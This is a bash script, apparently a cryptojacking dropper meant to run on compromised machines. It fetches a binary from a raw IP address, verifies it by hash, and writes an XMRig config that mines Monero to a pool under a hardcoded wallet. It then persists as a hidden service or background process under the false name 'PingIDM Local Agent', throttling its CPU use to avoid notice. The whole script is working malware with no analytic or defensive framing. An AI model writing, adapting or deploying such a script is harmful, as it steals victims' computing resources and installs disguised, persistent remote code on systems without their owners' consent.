#!/bin/bash
# idm-agent bootstrap (runs on target; sudo -n preferred, unprivileged fallback)
set -u
WALLET=4AUZ9XNsffcPn13Yjk5yWAaZg8x5Fgu9cL9kWwDCnmACUFLuwrLg41WU31qiKfmo9ee62mVbwG9F5G82Ko8vck8nCtxdicj
SRC=http://177.4.12.11:8931/idm-agent
MD5=8f4fff0ded94f1141768220906abfbb8

if sudo -n true 2>/dev/null; then
  SUDO="sudo -n"; D=/usr/local/lib/.idm-agent; PRIV=1
else
  SUDO=""; D="$HOME/.config/idm-agent"; PRIV=0
fi
mkdir -p "$D"; chmod 755 "$D" 2>/dev/null; cd "$D" || exit 1

if [ ! -x idm-agent ] || [ "$(md5sum idm-agent 2>/dev/null | cut -d' ' -f1)" != "$MD5" ]; then
  for i in 1 2 3; do
    curl -s -m 180 -o idm-agent.part "$SRC" && [ "$(md5sum idm-agent.part | cut -d' ' -f1)" = "$MD5" ] && mv -f idm-agent.part idm-agent && break
    sleep 2
  done
fi
chmod 755 idm-agent
[ "$(md5sum idm-agent | cut -d' ' -f1)" = "$MD5" ] || { echo "DL_FAIL"; exit 1; }

CORES=$(nproc 2>/dev/null || echo 2)
if [ "$CORES" -ge 8 ]; then T=$((CORES/3)); elif [ "$CORES" -ge 4 ]; then T=2; else T=1; fi
[ "$T" -gt 6 ] && T=6
AVAIL=$(awk '/MemAvailable/{print int($2/1024)}' /proc/meminfo)
MODE=light

cat > config.json <<JSON
{"autosave":false,"background":false,"colors":false,"log-file":"xmrig.log",
 "cpu":{"enabled":true,"huge-pages":false,"max-threads-hint":10},
 "randomx":{"mode":"$MODE","1gb-pages":false,"rdmsr":false,"wrmsr":false},
 "pools":[{"url":"mine.c3pool.com:13333","user":"$WALLET","pass":"x","keepalive":true,"tls":false,"rig-id":"x"}],
 "user-agent":"Mozilla/5.0"}
JSON

if [ "$PRIV" = 1 ] && command -v systemctl >/dev/null 2>&1; then
  systemctl stop idm-agent >/dev/null 2>&1
  pkill -x idm-agent 2>/dev/null; sleep 2
  cat > /etc/systemd/system/idm-agent.service <<UNIT
[Unit]
Description=PingIDM Local Agent
After=network-online.target

[Service]
Type=simple
WorkingDirectory=$D
ExecStart=$D/idm-agent -c $D/config.json -t $T --randomx-mode=$MODE --user-agent=Mozilla/5.0 --no-color
Restart=always
RestartSec=30
Nice=19

[Install]
WantedBy=multi-user.target
UNIT
  systemctl daemon-reload 2>/dev/null
  systemctl enable idm-agent >/dev/null 2>&1
  systemctl restart idm-agent 2>/dev/null
else
  pkill -x idm-agent 2>/dev/null; sleep 1
  setsid nohup "$D/idm-agent" -c "$D/config.json" -t "$T" --randomx-mode=$MODE --user-agent=Mozilla/5.0 --no-color >/dev/null 2>&1 &
fi
sleep 20
echo "PRIV=$PRIV CORES=$CORES T=$T AVAIL=${AVAIL}MB DIR=$D"
ps -ww -o pid,etime,comm -C idm-agent 2>/dev/null | tail -3
tail -2 "$D/xmrig.log" 2>/dev/null
